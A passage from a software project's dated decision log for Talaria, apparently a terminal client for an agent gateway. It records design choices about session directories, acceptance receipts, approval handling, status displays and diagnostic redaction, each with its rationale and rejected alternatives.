before building), each followed by a repair. Over the 42 units measured in both rounds when this
entry was written, the simulated builder's contradictions fell from 453 to 323 and its blocking
questions from 332 to 280, and no unit was judged buildable without questions in either round, so
planners should expect to settle edge cases at planning time.

**Rejected alternatives.** (a) The whole specification in the issue body: over GitHub's limit for
most units, and it buries the contract. (b) Specifications outside the repository, such as a gist or
a wiki: they drift from the code they describe. (c) One issue per phase with no sub-issues: too
coarse to give one unit to one builder, and the board could not show progress inside a phase.
(d) One drafting pass with no review: the first simulated-builder round found every unit
unbuildable without questions.

**Revisit when.** Phase 1 finishes: count the questions builders actually raised against the issue
and its specification, and keep or drop the review rounds on that evidence. Or Hermes moves far
enough past v0.22.4 that the planning-stage re-check rewrites most cited facts, which would turn the
committed specifications from a help into upkeep.

## 2026-09-06

### Talaria adopts the launch directory as the session's working directory at creation (Live 13 option (c), #157)

**Decision.** On every `session.create` Talaria initiates, the request carries the resolved
launch directory as `cwd`; the interface always shows both the launch directory and the
directory the agent actually reports, and never claims a directory the gateway did not adopt.
`session.resume` sends nothing, a socket reconnect re-sends nothing, and `session.cwd.set` is
never called. Jeff selected option (c) on parent #139 with the costs stated — the largest of
the three implementable options, a real behaviour change for the agent rather than a
presentation change, and new interface scope late in the run.

**Rationale.** Item 12's complaint was the agent reporting one directory while Talaria displayed
another. A request the gateway cannot use is silently replaced by its own default, so only the
reported value counts: the status (`unreported`, `reported`, `adopted`, `not-adopted`,
`moved`) is derived from the request and the reports at every fold, adoption is silent, and a
mismatch speaks once on the transcript where the operator reads. The bar's `cwd` segment is
unchanged — it shows the launch directory, as the frozen status-line contract defines.

**Rejected alternatives.** (a) Unchanged behaviour with a recorded deferral — leaves the
complaint in place. (a′) Unchanged behaviour plus honest labelling (inspector row only) — the
smallest answer to the complaint, superseded by the selection. (b) Inform the agent without
changing where tools run — not implementable on this gateway, which has no write route for
context or resources. (d) Keep the agent's directory and add the project to context and
permitted resources — not implementable either, since no permitted-resources model exists on
any observed route.

**Revisit when.** The gateway offers a context or resource write route, which re-opens (b) and
(d); or the two-project probe shows one conversation's directory change moving the other,
which blocks Live 13 and routes to the operator rather than converting into a pass.

### Receipt identity is split by key, and conversion never back-fills (#150's second ruling)

**Decision.** A v0.6.1 receipt carries three identities, each its own key:
`candidate_commit_sha` (the Talaria commit whose code ran), `install` (how the
product was installed — a source checkout at that commit, or a wheel with its
filename and digest), and `harness` (what wrote the receipt, its commit
required only when that harness is this repository's own tooling). The retired
`harness_commit` key is rejected outright, so no reader ever has to guess which
artefact a commit refers to. The tester field is a closed set of role labels
supplied by the controller's attested session-to-role map; the literal
`not recorded` is permitted only on gateway, session, terminal, and
harness.identity; private identifiers (pane coordinates, session names) are
refused wherever a string can hide; and `v061_evidence.py convert` turns the
filed receipts into the ruled shape from three admissible sources in order —
what the receipt says, what is on disk, an attestation recorded with its date —
with nothing back-filled and no attestation defaulted.

**Rationale.** The tester's three objections were consumer findings against the
first contract: one key held two facts (the frozen target under test and,
sometimes, nothing at all about the harness), two receipts had already grown a
richer shape than the schema allowed, and a pane identifier had already reached
a public tree. Splitting by key makes every identity checkable independently;
the attestation rule makes provenance an argument rather than a guess; and the
all-or-nothing convert refuses the one thing the ruling names unforgivable —
inventing a value no source can support.

**Revisit when.** A future lineage needs a fourth identity key (add it beside
the three and retire nothing), or a live case genuinely captures neither the
receipt's nor the disk's story — which is a re-capture, not a conversion
loosening.

## 2026-09-05

### The v0.6.1 acceptance lineage rides the version-agnostic workflow, not a parallel one

**Decision.** Receipt routing in `scripts/acceptance/v050_receipt.py` names
three shapes — v0.5.0, v0.6.0, v0.6.1 — and fails loudly on any unrecognized
`schema_version` instead of falling through to the oldest rules; the fallthrough
was the release-blocking defect (the run's thirteen filed receipts all failed on
v0.5.0 fields). The v0.6.1 generator (`scripts/acceptance/v061_evidence.py`)
imports the v0.6.0 install probe, digests, and exclusive writes rather than
copying them, refuses to record before the version bump, requires a
human-supplied `applies_to_candidate` sentence for every receipt filed on an
earlier head, and takes the expected receipt count as a parameter. The gate
identifier is `v0-6-1-daily-driver`, declared once in its own analysis document.

**Rationale.** The release workflow is version-agnostic: it resolves the
manifest, gate, and evidence root from the tag. A lineage that hooks into that
path needs no workflow edits at release time and cannot drift from it. The
`applies_to_candidate` attestation replaces the v0.5.0 harness-bytes-identity
check for live receipts, because a live test rides the frozen head of the wave
it ran on and the honest statement is a sentence naming what has not changed —
enforced by the verifier, inspected by the reviewer. The no-waiver READY rule
(pass 21, fail 0, blocked 0, reserved 0) is machine-enforced at both record and
verify time; the tester field requires a bare role label because session and
pane names are number-suffixed in this run, making a digit a reliable tell.

**Rejected alternatives.** Conforming the filed receipts to the v0.6.0 shape
(false release and tester values). A parallel workflow per release (drift).
Re-running the generator over tester receipts (they are live products, not
transcriptions). Widening the v0.5.0 harness-identity check to the v0.6.1
heads (the attestation carries more information than a diff can).

**Revisit when.** A v0.7.0 lineage lands (add the branch beside the others and
retire nothing), or a live case legitimately needs a waiver path — which should
be an explicit contract change, not a tooling edit.

### Diagnostics are inspector-only: the status region's seam surface and caret row are retired

**Decision.** The seam board (roster, approval-detail, http-runner,
kanban-dispatcher) renders in the inspector's Diagnostics section alone; the
status region above the composer renders no seam rows, actionable or stale
(#144). The standalone `caret: <region>` row moved from the status region into
the inspector's Context section as its first row. `split_seam_lines` and
`seam_row_stays_visible` (`talaria/domain/compat.py`) are deleted — the #122
rule that kept actionable and stale rows above the composer had no remaining
consumer once the region stopped being a seam surface.

**Rationale.** #122's two-surface split meant every actionable or stale seam row
rendered twice — once above the composer and once in the inspector — which is
the duplicate display #144 exists to close. A refusal path that restored the
region copy would rebuild the same duplicate, so a move the inspector cannot
take now drops the board until the next paint retries it. Blocking
compatibility verdicts still notice through the transcript, and a transport
that is down still surfaces through the connection notices and the fleet rows,
so no failure loses its only visible home.

**Decided by.** Parent issue #139's child #144 (review wave W2, lane B),
operator feedback items 9 and 10; the I4 trigger finding is bound to `dd4e87d`
on the child before the repair commit.

**Revisit when.** An operator asks for actionable seam rows back in the
composer area — that is a new two-surface design and must not quietly
resurrect the keep-visible rule this entry retires.

### The slash-command menu is a sectioned list with wire-derived badges (D5/#146)

**Decision.** The slash-command palette is structured as one flat scrolling list
divided into labelled sections: Talaria's own controls first, then the
gateway's categories in wire delivery order, and a dedicated Skills section
last. A remainder Uncategorised section renders only when non-empty. Badges
appear strictly on skill rows and carry the wire `origin` field verbatim in
lowercase (`[bundled]`, `[hub]`, `[local]`, or unexpected wire strings).
Registry rows carry no origin badge. Empty sections (including currently empty
User and Plugin buckets) are omitted entirely.

**Rationale.** Operator selection (Jeff, 2026-09-05) on issue #146. A two-level
menu was rejected because it hid commands one level down where filter-as-you-type
had to reach across stages. A flat list with badges only was rejected because it
produced an undifferentiated wall of ~140 commands. Provenance is strictly
un-synthesized: only the `skills` map carries an `origin` field on the wire
(re-probed on Hermes `71f8c60f` superseding I10 for skills); registry rows
possess only gateway category taxonomy.

**Decided by.** Operator selection recorded on issue #146, with architect
placement ruling for the updated wire contract.

**Revisit when.** The gateway populates the User or Plugin command buckets or
publishes an origin field on registry rows.

## 2026-09-04

### v0.5.0 receipt re-verification is retired (superseded)

**Decision.** The committed v0.5.0 acceptance evidence stays byte-identical in
history, but nothing re-verifies it against the live tree anymore: the
`test_committed_acceptance_receipts_match_current_harness` test is removed
from `scripts/acceptance/test_v050_harness.py`. Retirement ends the
re-verification obligation; it does not touch the evidence.

**Rationale.** The harness-ancestry rule (`_harness_commit_matches`,
`scripts/acceptance/v050_receipt.py`) compares the whole `scripts/acceptance`
directory between the receipt commit and HEAD, so every harness evolution —
however additive — permanently reds re-verification of the frozen v0.5.0
receipts. Per-release whole-directory pinning cannot survive any harness
evolution, which makes the test a one-way gate: green only on branches that
never touch the harness again. The version-agnostic release path each release
verifies only its own tagged manifest, so no release depends on this
re-verification. The ancestry rule itself and its fixture-pinned tests stay in
force for current-version evidence.

**Decided by.** Operator, explicit direction for the v0.6.0 release path
(branch `work/060-release-path`).

**Revisit when.** A future release needs to re-attest v0.5.0 evidence against a
newer harness — then re-record the v0.5.0 receipts at the new harness commit
instead of resurrecting this test, or scope the ancestry comparison to a
per-release file set.

## 2026-09-03

### Script rows belong to the bar by output version, not by negotiation (#125)

**Decision.** A status script's stdout renders on the true-bottom bar if and only if it is a
valid version-2 JSON document (`{"version": 2, "rows": [...]}`); every other stdout — plain
text, scalar/array JSON, or an invalid document — keeps the existing in-body region behavior
byte for byte. Only a JSON *object* engages the document protocol, so a v1 script printing a
bare number keeps rendering that number. Coexistence between the bar and `StatusRegion` is by
ownership (v2 rows vs v1 rows plus the marker), never by z-order; `status_region.py` is
untouched. `tests/status/test_process_contract.py` (intake through a real child),
`tests/ui/test_status_bar.py` (bar rendering and ownership), and
`tests/ui/test_status_region.py` (coexistence only) pin each side.

**Rationale.** The v1 output contract in `docs/formats/status-line.md` is frozen, and moving
plain-text rows to the bar would break it along with every deployed script. Gating on the
object shape makes the new surface purely additive: no existing test changed, and the one
widget behavioral fix found during implementation (a row-count change needs
`refresh(layout=True)`, not a repaint) is pinned by the multirow placement tests.

**Rejected alternatives.** Moving all script rows to the bar was rejected because it rewrites
the frozen v1 contract. Treating every JSON-looking stdout as a document was rejected because
it would turn a v1 script's literal `"123"` into an `invalid_document` marker. A second
runner or a planning-time script execution was out of scope per the unit's non-goals.

**Revisit when.** A version-3 output document is specified, or the bar/region ownership split
is renegotiated with #122's diagnostics work.

## 2026-09-01

### Talaria's reduced-motion setting is the sole animation authority

**Decision.** Talaria sets Textual's animation level from restart-scoped `ui.reduced_motion` alone:
`none` when enabled and `full` otherwise. An inherited `TEXTUAL_ANIMATIONS` value does not override
that choice. Commit `f46aa77` and
`tests/ui/test_motion.py::test_talaria_motion_setting_is_the_sole_animation_authority` pin both
directions in separate processes.

**Rationale.** A single documented setting must produce the same motion policy in every launch
environment. Honoring an inherited framework variable would create a second, undocumented authority
that could silently contradict the value Talaria injects into its own widgets.

**Rejected alternatives.** Honoring `TEXTUAL_ANIMATIONS` when `ui.reduced_motion` is false was
rejected because ambient process state would then change an accessibility behavior that Talaria
documents as restart-scoped configuration. Combining the two values was rejected because no public
precedence or merge semantics exist.

**Revisit when.** Talaria formally exposes a framework-level animation override, or its configuration
contract defines how that override composes with `ui.reduced_motion`.

### The 20-to-31-column status band starts compact and yields to measured overflow

**Decision.** The narrow status band begins with compact `task_progress` and `connection` segments.
The ordinary truncate-then-drop loop may demote or remove `task_progress` when their rendered values
do not fit. Commit `1bb6d9e` and the transition table in `tests/ui/test_status_bar.py:176-202` pin the
choice.

**Rationale.** A width band can state which information receives a chance to render, but only the
rendered values reveal whether both segments fit. Starting compact preserves useful task state at 20
columns without weakening the invariant that `connection` is the last surviving segment.

**Rejected alternatives.** Dropping `task_progress` at 20 columns wastes available space. Pinning it
to its minimum form throughout the band suppresses useful detail before overflow requires it.

**Revisit when.** The minimum legibility requirement or the status-bar breakpoint contract changes.

## 2026-08-18

### Every determinism check in the gate is paired with a correctness check, or it says why not

**Author.** v0.4 unit U8, CR8's determinism-claim pass run in-thread after the lens did not return,
2026-08-18.

**Decision.** A `*_determinism` check in `talaria/replay/gate.py` — one comparing two replays of the
same corpus — must be accompanied by a check comparing the same quantity against something computed
outside both runs, or carry a comment stating why the quantity cannot be deterministically wrong.
Two such pairs exist now: `fleet_rendered_age_determinism` with
`fleet_ages_come_from_the_corpus_clock`, and `fleet_derived_focus` with
`fleet_focus_names_the_driving_connection`.

**Rationale.** A two-run comparison ranges over run-to-run variation only. A quantity computed from
inputs both runs share is outside that range by construction, so a wrong-but-stable value passes.
Measured rather than argued: five mutations of `derive_focus_profile`, including one naming a
connection absent from the corpus, all survived `fleet_derived_focus`; and a wall clock substituted
for the frame clock survives `fleet_rendered_age_determinism` because two replays finish inside one
rounding unit. The check is not weak — it measures a different property than its name suggests, and
the name is what a reader believes.

**The ground truth must be declared, not derived.** The correctness check's expected value comes from
`FleetCorpus.focus_profile`, a literal the builder sets beside the landing frame it writes. Calling
`derive_focus_profile` to produce it would compare the function with itself — the shape this unit had
already shipped once, in an assertion comparing `item.epoch` against the constant it was set from.

**Rejected: strengthening the determinism check instead.** There is nothing to strengthen. No corpus
size, speed pair, or checkpoint density makes a two-run comparison sensitive to a value both runs
compute identically.

**Rejected: asserting correctness only in unit tests.** That was the state this finding was found in.
The unit tests did drive the derivation directly and were green; the gate — the artifact whose output
is published as a release claim — could not fail. A green gate check standing beside a real unit test
is worse than no gate check, because it is cited.

**Revisit when** a fleet check's quantity stops being a pure function of the corpus — per-connection
gate replay (U8B) introduces real transport variation, and some of these pairs may collapse back into
one honest determinism check at that point.


### An approval's expiry is unconditional; only its presentation is focus-scoped

**Author.** v0.4 unit U6, operator ruling after the alias-pinning gate failed, 2026-08-18 (R18, AE2).

**Decision.** `age_out_approvals` in `talaria/domain/state.py` withdraws every approval past
`APPROVAL_STALE_AFTER` regardless of which session is focused. Its two *presentation* effects — the
`withdrawn_approvals` counter and the transcript line — remain scoped to the focused session.

**Rationale.** The focus scoping was right about the effects and wrong to carry the removal with
them. Its own docstring gives the effects' reason and that reason still stands: ageing session A's
approval while B is focused would increment B's counter and write A's line into B's transcript,
because both effects belong to the one focused surface. What did not stand was the clause that
followed — that the prompt ages "when A is focused again". Review round eight established that a
session whose runtime id has been trimmed out of its row's four-slot window can never be focused
again, so the deferral was permanent and the prompt leaked.

Measured before the change, twelve ordinary land-approve-switch-away cycles against one durable row
left twelve outstanding prompts, and ageing at *a thousand times* the threshold removed exactly one:
the focused one. There is no other clearing path — no gateway `approval.expire` event exists,
answering requires focus, `focus_session` deliberately retains `prompts`, and nothing drops prompts
on row retirement or eviction.

**What makes the expiry visible.** The queue is derived, so removing the prompt removes its queue
item, and that withdrawal is the notice wherever the session has a surface. Where the session is
focused, the counter and transcript line fire as before. No expiry is silent where a surface exists
to show it.

**Rejected — pinning a runtime alias while a prompt references it.** That was the first choice and it
failed its quantification gate: eleven permanent pins after twelve cycles, unbounded, which would
have relocated the growth the four-slot bound exists to prevent. Recorded in `QUEUED.md`.

**Rejected — capping the prompt registry the way rows are capped.** A cap bounds the structure by
dropping prompts rather than expiring them, which loses a human-blocking approval silently. Expiry
withdraws on a stated threshold and says so.

**Revisit when.** Pinning is re-asked under the new bound — four slots plus approvals arriving inside
one stale window — which is now a number that can be stated. If it is taken, the phantom class ends
and the unplaceable fold and both its constants become machinery for an unreachable state; delete
them then, per the fold's own revisit clause above.

## 2026-08-18

### The unplaceable fold refuses only what would be answered blind

**Author.** v0.4 unit U6, operator ruling on review round seven, 2026-08-18 (R18, KTD2).

**Decision.** The needs-you queue's unplaceable fold — which refuses approvals across a connection
while a phantom approval stands on it — applies only to approvals Talaria holds **no gateway request
id** for. An approval carrying an observed request id is answerable regardless of phantoms.

**Rationale, and it is a fact about the gateway rather than a judgement.** The fold's premise was
that a phantom might belong to any session on the connection, so answering a sibling could land on
the phantom's queue entry. That is true only of a *blind* answer. Verified in the read-only Hermes
core before the change was made, at the operator's gate:

* `tools/approval.py:2655-2658` — `if request_id:` selects `targets` by exact id match and, on no
  match, `return 0`. There is no fallthrough.
* The head pop, `queue.pop(0)`, is the `else` of an `if/elif/else` and is structurally unreachable
  whenever a request id is present.
* `tui_gateway/methods_prompt.py`'s `approval.respond` handler passes `request_id` through verbatim
  and returns `{"resolved": count}`; it never retries without one.

So an id-carrying answer is aimed by id and cannot reach a phantom's entry, and a stale id is a
no-op rather than a blind pop. The fold as first written refused approvals that were never at risk.

**Rejected — keeping the wide fold and correcting only its sentence.** That was the round-six repair
and it left the round-seven defect intact: the constant promised an expiry exit that does not exist
off-focus, because `age_out_approvals` is scoped to the focused session
(`talaria/domain/state.py:1454`). Narrowing the fold removes the situations in which that promise had
to be made at all, rather than making a smaller false promise.

**Rejected — fixing the root here.** The root is that a runtime alias can be trimmed while a prompt
is still registered under it. Pinning the alias would remove the phantom class outright, but it
reopens U3's four-slot memory bound, which is a reviewed decision and not U6's to change. Recorded as
a P0 candidate in `QUEUED.md` with the ceiling that has to be quantified first.

**Revisit when.** The alias pinning above lands, at which point *one* of the fold's two preconditions
stops occurring. Also revisit if a gateway revision ever resolves an approval positionally *despite*
a supplied request id, which would invalidate the targeting evidence this entry rests on; the three
citations above are the things to re-check.

**The deletion half of that clause is WITHDRAWN — U8 checked, 2026-08-18, and found one.** It read
"the fold becomes dead code rather than a narrowed rule — delete it then", which assumed the phantom
was the *only* way an approval reaches this fold without an aimable id. It is not. A keyless
`approval.request` — one carrying no `request_id` at all — arrives from a supported input and lands
in exactly the same state, so alias pinning would remove one precondition and leave the other
standing. **The fold is load-bearing, not insurance with a stated trigger.**

Three verifications, each run against a current source rather than reasoned from the format:

* **The gateway emitted them.** `tools/approval.py` at the pinned read `7f4d15515` contains **zero**
  occurrences of `request_id`; the same file at the checkout's HEAD (`d8e238691`) contains it on eight lines (twelve occurrences). So
  every approval that gateway announced was keyless, and any v0.1–v0.3 recording taken against it
  carries them.
* **The recorder does not strip it.** `request_id` is never named in `talaria/recorder/redact.py`, so
  an absent id in a log is the gateway's silence and not redaction's.
* **The domain keeps the frame.** `_on_prompt_request` (`talaria/domain/state.py:2054`, minting at `:2099-2110`) mints a
  session-qualified synthetic key — `approval:<session>#<n>` — and leaves `observed_request_id`
  empty, which is the field the fold reads. Probed: a keyless `approval.request` on an adopted
  session yields one prompt, `request_id='approval:s1#1'`, `observed_request_id=''`.

**A recorded instance exists, which is stronger than the inference above.** Checked 2026-08-19 across
the development machine's own `~/.talaria/recordings/`: 15 of 38 recordings contain an
`approval.request`, and one of them holds **five keyless approval frames and no correlated ones**.
That is this project's own recorder capturing what the pinned gateway emitted, so the chain no longer
rests on reading the gateway's source alone. No recording is committed (R29), so the citation is the
check rather than the file.

**Corrected 2026-08-19.** This paragraph previously read "`grep -c "approval.request"` returns 0 on
every local corpus". It was measured over `corpora/` — two generated files — and generalised to
"local corpus", which in this project means the recording set (`talaria/replay/stress.py`,
`talaria/domain/session_list.py`). The sentence was false in the direction that made the unit's
evidence look weaker than it is.

**The corpus obligation stands, on its own reason.** U8's *replay* corpus must contain a keyless
approval — not because none exists anywhere, but because the determinism gate can only exercise the
fold if the corpus the gate replays reaches it. Discharged: `build_fleet_corpus`
(`talaria/replay/stress.py`) carries one, and `fleet_corpus_exercises_blind_approval` is a gate
condition rather than a note.

## 2026-08-17

### Answerability is a property of an item's source, never an inference from its kind

**Author.** v0.4 fleet-turn plan, unit U6, review round three (R14, R18, R24).

**Decision.** `build_queue` in `talaria/domain/queue.py` marks every `source=roster` item
`answerable=False` with `ROSTER_ITEM_NOT_ANSWERABLE`, and excludes roster items from the head, count
and feed accounting that decides which approval is next. The rule is checked before any rule that
reads `kind`, so no path through the answerability logic can reach a roster item.

**Rationale.** The roster is the fleet poll's status line: it carries a *word about* a prompt, not a
prompt. Mapping that word onto the same `kind` field a real approval sets is right — both answer
"what is this session waiting on" — but the answerability rules then read `kind` as though it also
answered "is there anything here to answer". A roster row saying `approval` produced an item with no
command, no observed request id, and `answerable=True`, because the lone-approval short circuit
returned before testing for a request id. Answering it would have sent `approval.respond` with
nothing to aim at, and that call pops the gateway's FIFO head — approving a command the operator
never saw. Excluding roster items from the accounting is the same finding's other half: a roster item
and a polled approval both carry `age_is_floor=True`, so the mixed-feed guard read them as one feed
and gave headship to the synthetic one.

**Rejected — a clause inside the answerability rules.** A condition reading "and not a roster item"
next to the request-id test is smaller, and it is what the next editor deletes while simplifying,
because nothing about its placement says why it is there. A rule keyed on the source states the
invariant where a reader looking for "can this be answered" will find it, and it generalises to the
next feed that carries a status word rather than a payload.

**Revisit when.** A feed appears that is derived from a status word *and* carries a real request id —
for example a roster that starts reporting the gateway's own request ids. Then the source is no
longer a proxy for "nothing to aim at", and the rule should key on the presence of an aimable id
instead.

### The needs-you queue is derived on every read, never stored

**Author.** v0.4 fleet-turn plan, unit U6 (R13, R14, R15, R19, KTD2).

**Decision.** `talaria/domain/queue.py` builds the whole queue from the registry rows, the focused
engine's prompt registry, the polled approval detail and the per-connection seam boards, on every
call to `fleet_queue()`. `FleetState` stores the queue's *inputs* and none of its output;
`FleetState.protected_keys()` derives the rows an item holds rather than reading a recorded set.

**Rationale.** R19 wants an expiry to clear the item and the count "in the same render boundary".
Derivation gives that by construction — the prompt leaves the registry and the item is gone, because
there was never a second copy to update. It also removes the whole class of protection bug U3's
`protected_keys()` docstring is a monument to: an item recorded under a runtime id loses its row when
the alias trims, and an item that is *made of* its row follows the row through a rebind with nothing
to re-anchor.

**Rejected — storing the queue and syncing it after every reduction.** The first draft did this and
it was wrong twice over: the list of reductions that can change the queue is a list somebody has to
keep true, and clobbering `queue_item_keys` on every fold silently disarmed the hand-recorded
protection U3's tests pin. The stored field survives for callers that must protect a row for a reason
the queue cannot see, and the two sets are unioned.

**Revisit when.** A profiler shows the per-read build costs anything at fleet scale. It is one pass
over the rows with an early status check, and `protected_keys()` is only reached when retirement or
the memory bound actually has work to do.

### One approval rule, three callers: the card, the queue, and the registry that refuses

**Author.** v0.4 fleet-turn plan, unit U6 (R18 as amended 2026-08-17, KTD9).

**Decision.** `approval_block_reason()` in `talaria/domain/queue.py` decides whether an approval may
be answered. `prompt_view` reads it to mark a card, `build_queue` reads it to mark an item, and
`respond_to_prompt` refuses in the same two cases with the "nothing was sent" wording of the same two
sentences. A session's second approval is never answerable; its head is answerable when the gateway
sent a request id for it, and refused — uncorrelated, deny-all unchanged — when it did not.

**This entry described the intent and not the code until 2026-08-17.** As first written, and as the
function's own docstring said, there were three callers; there were two. `respond_to_prompt` had its
own inline copy of the two branches, and review found them disagreeing in a reachable state: with the
head approval settled after an ambiguous outcome, the queue offered the second while the registry
refused it. Both readers now call the one function, a settled approval still counts in the
head-of-queue accounting because latching means the outcome was never confirmed, and
`test_the_queue_and_the_registry_agree_across_the_whole_rule_space` drives both over the rule space
so the claim has a check behind it rather than a sentence. Count the callers before writing the
number — see the `LEARNINGS.md` entry of the same date.

**Rationale.** R18's amendment closes the queue-head hazard by correlation rather than by refusal:
the running revision synthesizes a `request_id` per approval entry and `approval.respond` forwards
it, so an answer can name the entry it means. The head-of-queue half is a *tightening*: the gateway
resolves from its queue's head, so an answer aimed past the head lands on the head, which the old
blanket refusal happened to prevent and no longer needed to.

**Rejected — leaving the card projection on the old blanket rule.** It would have offered less than
the registry allows, which is safe, and would have put two rules where one fact is — the exact shape
that let a screen and a registry disagree before.

**Revisit when.** A probed baseline floor guarantees `request_id` semantics everywhere Talaria runs;
the uncorrelated branch can then go.

### Per-connection seam boards, because the queue must say which connection it could not ask

**Author.** v0.4 fleet-turn plan, unit U6 (operator ruling of 2026-08-17, R24).

**Decision.** `FleetState.seam_boards` holds one board per connection; `TalariaApp.seams` is now a
property over the focused connection's entry rather than a single field. U5 deferred the question —
one board or one per connection — to the queue as the first consumer of fleet-wide state, and the
queue answers per-connection.

**Rationale.** The queue has to name, per connection, what that connection could not be asked: a
connection that answers no roster and no approvals is, from the items alone, indistinguishable from a
connection with nothing waiting on it, and an empty queue that means "we could not ask" reads as "you
are free". One board can only ever describe one connection, so the notice for a second one would
have had nothing to read.

**Revisit condition fired, 2026-08-18 (v0.4 U7).** The app now dials more than one connection at
once: `build_live_app` assembles the `ConnectionSet` and hands it to `TalariaApp` as frame source,
ensurer and fleet, so the transport wiring U2 built has its consumer. The map was ready, as this entry
predicted, and what it did *not* anticipate is that a per-connection map is only half the answer —
`TalariaApp.seams` reading the focused entry was correct and stayed, while what had to become
per-connection was the **probing**, which ran solely from the focused connection's callback. See
"A background connection is probed and swept in one round" below.

### Inline answers are a descent, not a key pair

**Author.** v0.4 fleet-turn plan, unit U7 (KTD7/KTD9/AE11). **A deliberate deviation from the plan's
wording**, which says "explicit approve/decline keys".

**Decision.** `enter` on an answerable approval row in the `/needs` list opens a second level of named
choices — the gateway's own, plus a decline whose value comes from `decline_value` — and choosing one
sends it through `respond_live`, the same function both prompt cards use. There are no new keys, in
the dialog or globally.

**Rationale.** `PickerDialog` gives every printable key to the filter on purpose, and the same plan
sentence that asks for approve/decline keys also asks that typing filters. An `a`/`d` pair takes two
letters back out of a filter that a hundred-row list is navigated with; `ctrl+`-something for a modal
is worse, and the dialog already has a descent (`/models` uses it between a provider and its models).
The descent also makes "never an empty choice" structural rather than enforced: every offered answer
is a row carrying a value somebody named, so no path here can send one nobody read.

**Rejected alternatives.** *`a`/`d` keys as written* — costs the filter two letters and contradicts
the plan's own picker conventions. *A control chord* — invents a binding for a surface that has none
and that the operator has no reason to know. *A free-text answer control* — an empty approval choice
is read as **approved** by the gateway's consumer (`tools/approval.py:3291`, `:3320`), so a control
that permits an empty answer permits an accidental approval.

**Cost.** Two `enter` presses instead of one key. For an act that approves a command, the second
explicit step is arguably the right price rather than the cost of the design.

**Revisit when.** The dialog grows a non-filtering key region, or a fleet operator reports the second
press as friction in a real session.

### A background connection is probed and swept in one round

**Author.** v0.4 fleet-turn plan, unit U7 (operator condition four of 2026-08-18, R9/R14/R24).

**Decision.** `TalariaApp.sweep_connection(profile)` runs a seam probe **and** a `session.list` +
`session.active_list` sweep against one non-focused connection, folding both into that connection's
own entries. It fires when a background connection reports `connected` and again on the five-minute
revalidation timer, each connection judged due against its own board's clock. The probe half sends an
empty `session_id` and no `HealthProbe`: the focused session belongs to a different gateway and
`admin_client` is the home profile's admin surface, so the `http-runner` seam stays never-observed on
a background connection — which costs the queue nothing, because `connection_notices` reads exactly
the `roster` and `approval-detail` seams.

**Rationale.** Probing alone is a regression wearing a fix's clothes. A background connection with no
board makes the queue say "capabilities not probed … its sessions are not in the queue" — true, since
the only roster fold in production is reached from `open_sessions_picker` for the focused profile
alone. A probe deletes that sentence and enumerates nothing, so the queue stops saying it never
looked while still never having looked. The sweep is what earns the silence.

**Rejected alternatives.** *Probe only, and add a "never polled" line to `connection_notices`* — keeps
the queue honest without touching the data path, but the honest line then fires for every connection
including the focused one at every launch, and a notice that is always present is a notice nobody
reads; it also edits merged U6 domain code to describe a gap rather than closing it. *Build the KTD2
poll loop here* — `next_poll_due_at` (`talaria/domain/registry.py:265`) has the cadence arithmetic and
no production caller, and a 30-second backstop against every configured gateway is a standing traffic
commitment that belongs to a unit that names it, not to a composition-root commit. That gap is
reported open rather than closed quietly. *Reuse the focused `admin_client` for a background health
probe* — attributes one gateway's process health to another, which is the class of false claim this
release keeps producing.

**Revisit when.** The KTD2 poll loop lands. `sweep_connection` becomes its per-connection body and the
five-minute revalidation stops being the only cadence a background connection has.

### A seam is a named capability, not a method — and its absence is a sentence, never a zero

**Author.** v0.4 fleet-turn plan, unit U5 (R9, R10, R12, R24, KTD4, KTD11).

**Decision.** `talaria/domain/compat.py` gains a seam catalogue beside the method baseline. Four
seams — `roster`, `approval-detail`, `http-runner`, `kanban-dispatcher` — each carry the feature
their absence disables, and the status region renders one line per seam with its source and the age
of the observation behind it. A probe verdict about a *method* maps onto a seam classification;
nothing renders a seam from an empty collection.

**Superseded in part, 2026-09-05 (#144).** The render-location clause above — "the status region
renders one line per seam" — no longer holds: #122 moved routine rows into an inspector
Diagnostics section, and #144 retired the region's remaining actionable subset, making the
inspector the board's only surface. The catalogue, the sentence-per-absence rule, and the
no-invented-URL rule stand unchanged.

**Rationale.** R10's failure mode is a surface that shows an empty board because its data source is
gone and says "0 cards". The only structural defence is that the renderer never sees a count for a
source it has not heard from: a seam with no observation renders "not observed" with the feature
named, which cannot be mistaken for zero work.

**Rejected — giving `kanban-dispatcher` a probe URL.** No route exists at the running revision.
Inventing one and reading its 404 as absence is the `absent_capability` misdiagnosis committed one
layer further out, so the catalogue entry has no method and no path and the seam renders
never-observed until a real route exists. The absence of a field to put a URL in is the enforcement.

**Rejected — one blanket "is it working" flag.** Never-observed, absent, incompatible, degraded and
parameter-invalid are five different operator actions. Collapsing them would put "upgrade your
gateway" and "you typed the wrong profile" behind the same word, which is the defect this unit
closes.

**Revisit when.** A dispatcher route ships, or a seam needs a per-connection *history* rather than a
current state — the board holds one observation per seam by design, which is enough for a status line
and not enough for a timeline.

### A method's absence blocks the daily-driver verdict only if the daily driver needs it

**Author.** v0.4 fleet-turn plan, unit U5 (KTD4, AE7).

**Decision.** `MethodBaseline.blocks_daily_driver` is `False` for `session.active_list` and
`approval.pending`, so their absence names a disabled seam and leaves `CompatReport.ready` alone.
Every other entry keeps the v0.1 behavior unchanged.

**Rationale.** The daily-driver verdict answers "can this gateway run Talaria at all". U1 verified
that the process serving this machine's WebSocket has no `approval.pending` — and it runs the
single-session core perfectly. Blocking on it would report every gateway at the old pin as
incompatible forever, which drains the flag of the only meaning it has.

**Rejected — deriving the rule from the classification** (`presence-only` never blocks). It would
have given the same answer today and the wrong one tomorrow: whether a capability is *required* and
how it is *probed* are unrelated questions, and a future required method probed bare would silently
stop blocking.

**Revisit when.** The fleet surfaces stop being additive — if a release makes the roster a
precondition for launching at all, the roster's entry flips and the verdict follows.

### Probe diagnostics are gateway text and pass the same boundary as everything else

**Author.** v0.4 fleet-turn plan, unit U5 (R22, R23).

**Decision.** A probe's error message reaches a seam line only through
`redact_probe_detail` — whitespace collapsed, `Bearer` blobs withheld, URL-ish tokens handed to the
recorder's `redact_url`, credential-shaped `name: value` pairs withheld, then clipped to one line —
and is rendered through `literal_text` like every other untrusted string. Response *bodies* are never
read into a diagnostic at all; only the error code and message are.

**Rationale.** R22 names "probe diagnostic" in the same list as the frame log and the status payload.
The deny-set is imported from `talaria/recorder/redact.py` rather than restated, so a pattern added
there protects this surface in the same commit.

**Rejected — withholding gateway text entirely.** It would make the canary tests trivially true and
the diagnostic useless: "session not found" and "request_id required" are different facts, and the
whole point of the parameter-invalid classification is telling an operator which one happened.

